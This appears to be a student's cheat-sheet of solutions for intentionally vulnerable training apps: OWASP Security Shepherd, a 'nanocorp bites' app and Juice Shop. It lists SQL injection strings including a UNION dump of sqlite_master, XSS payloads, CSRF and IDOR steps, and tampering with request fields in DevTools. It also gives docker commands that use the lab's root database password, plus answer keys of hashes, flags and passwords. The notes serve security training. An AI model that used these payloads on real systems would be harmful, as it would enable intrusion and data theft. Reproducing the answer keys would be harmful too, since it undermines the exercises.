# Updated

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

## security shepard

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

### 1. csrf

copy the ip:port in the box in the last
append get path from above (shown in purple colour after GET)
replace the exampleId by what id you will get there 
(between the GET and that box , shown in purple colour number)

--

#### Step 1: add your ip and port

Eg :- http://192.168.20.113:30221

#### Step 2:

"GET /root/grantComplete/csrfLesson?userId=exampleId"
Mentioned in the page and replace the exampleId with the id on the page
http://192.168.20.113:30221/root/grantComplete/csrfLesson?userId=1920245357

### 2. sql injection

try below

```text
' OR '1'='1
" OR "1"="1
" OR 1=1 --(space)
```

### 1. XSS (cross site scripting)

try below

```text
<img src='#' onerror="alert('xss')">
```

--

```text
<img src= x onerror = alert(1)>
```

//backup docker for safety (try this if nothing works)

```bash
docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "
SELECT table_schema, table_name
FROM information_schema.tables
WHERE table_schema NOT IN ('mysql','information_schema','performance_schema','sys');"

docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "SHOW DATABASES;"
```

https://github.com/sahinyes/owasp-shepherd-writeups

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

## nanocorp bites

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

### 1. reflected xss

in restaurant tab do

```text
<script>alert('xss')</script>
```

and hit search
then modify the path from 'restaurant' to 'form'

--

```text
http://192.168.70.178:51571/restaurant/4?from=<script>alert(1)</script>
```

### 2. stored xss

in profile do

```text
<img src='#' onerror="alert('xss')">
```

--

go to profile 
display name
paste this

```html
<b>bold</b><img src=x onerror=alert('Stored-XSS')>
```

save changes

### 3. idor

type this below path after ip:port

```text
/orders/1
```

--

create 2 accounts
place order from both accounds 
got to any account http:ip:port/order/id
id here will be the other account order number nd u can access it

---

extra:--

```bash
docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "SHOW DAiTABASES;"

docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "
SELECT table_schema, table_name
FROM information_schema.tables
WHERE table_schema NOT IN ('mysql','information_schema','performance_schema','sys');"

docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "SELECT * FROM tb_users;" SqlInjLesson
7f6bf34080979e0cebda5672e989c07ceec9fa4ee7b7c17c9e3ce26bc63e03c1

docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "SELECT * FROM customers;" SqlChalOne
fd8e9a29dab791197115b58061b215594211e72c1680f1eacc50b0394133a09f
```

```html
<iframe src='#' onload='alert("XSS")'></iframe>
```

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

## juice shop

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

```text
/score-board
```

-------

### 1.

go to /about
click on link
remove legal.md from path
click on acquisitions.md
OR 
ip:port/ftp/ and find the acquisitions.md

#### Ftp

Go to /ftp -> you will see acquisitions.md -> click on it

### 2.

type below path after ip:port

```text
/metrics
```

--

(DO THIS FIRST) security misconfig 
No need to login. Nav to /metrics -> prometheus -> you will see #type, #help -> (just seeing)solved

### 3.

login using username as 
'  OR TRUE -- 
password as
anything

--

Go to /#/login -> email: ‘ OR 1=1– after that -> password: 123456

### 4.

order somthing
go to application->session storage-> bid
change bid value

--

Login as admin -> 
add item to basket ->
open dev tools f12 ->  
network tab ->  
click till you see get 200 ->  
right click ->  
edit and resend

--

login as admin
add anything to basket
F12
any get 200
right click and choose edit and resend 
http://192.168.20.11:3000/rest/basket/2
send

### 5.

go to path /rest/products/search?q=
then q=')
Go to this below path after ip:port

```text
rest/products/search?q=qwert')) union select 1,2,3,sql,5,6,7,8,9 from sqlite_master--
```

--

(DO BEFORE LOGIN) SQL DUMP:
Paste url directly in browser

```text
http://192.168.20.11:3000/rest/products/search?q='))UNION%20SELECT%20sql,2,3,4,5,6,7,8,9%20FROM%20sqlite_master--
```

### 6.

login with 2 account
post some message 
edit with diff user name
post new

--

Go to product page and post a review.-> 
post -> f12 -> 
network tab -> click -> 
scroll to find json where your email appears -> 
change to bender@juice-sh

--

click item -> add review -> inspect -> networks -> 
201 (right click copy-> copy as fetch -> 
paste into the console and change the gmail name(author name) and press enter)

--

Log in to Juice Shop.
Go to any product page and post a review (any text/rating).
Open DevTools (F12) → Network tab.
Find the PUT request to /reviews.
double click a tab will open go down nd u find ur email just edit it with any below email ids and send .. thts it Done!!

----------

Click it → Go to Request → JSON payload.
Change the "author" value to another user’s email (e.g. uvogin@juice-sh.op).
Click Edit and Resend → Send.
Refresh the product page.
Common emails: uvogin@juice-sh.op, bender@juice-sh.op, admin@juice-sh.op
----------

Document link: https://docs.google.com/document/d/1V6WJoPWBuD9c5xQk6CsO8QsGAEcDq7ANJHGg-12_u5Y/edit?tab=t.ebpgx2nundds

Solutions

### 1.

```text
7708FE7311FECC85CF92E118392555F58B655ACAE9D844B114A718B58A1932B87BEE9A3BBF0EC63CC5335E59A0393675245F9A6038810D2AB4896AE82524A8BB
```

### 2.

```text
5E77AE5A0EEA3A137E6A239322C84662C2C72AE6B5379A8E1081601E23E8C45EB4A4F865CFA66DCB122F888544C86E64921BF6509588B3209FEF9A3FB01D259D
```

### 3.

```text
122E7EE0BAD50AE19DEABE1D36650E8185C27861A5800E10BCA5CA53CFC656AEDE43C705F8F54DEE6CBE32750DAC19DC015A395ADACE4A098B2990D225A9A6EC
```

### 4.

```text
https://github.com/OWASP/SecurityShep...
Battery777
```

```bash
docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "
SELECT table_schema, table_name
FROM information_schema.tables
WHERE table_schema NOT IN ('mysql','information_schema','performance_schema','sys');"

docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "SHOW DATABASES;"
```

### 5.

```bash
docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "SELECT * FROM tb_users;" SqlInjLesson
3c17f6bf34080979e0cebda5672e989c07ceec9fa4ee7b7c17c9e3ce26bc63e0
```

### 6.

```bash
docker exec -it sclab-s2-mysql mysql -u root --password=CowSaysMoo -e "SELECT * FROM customers;" SqlChalOne
fd8e9a29dab791197115b58061b215594211e72c1680f1eacc50b0394133a09f
```

### 7.

```text
DrumaDrumaDrumBoomBoom
```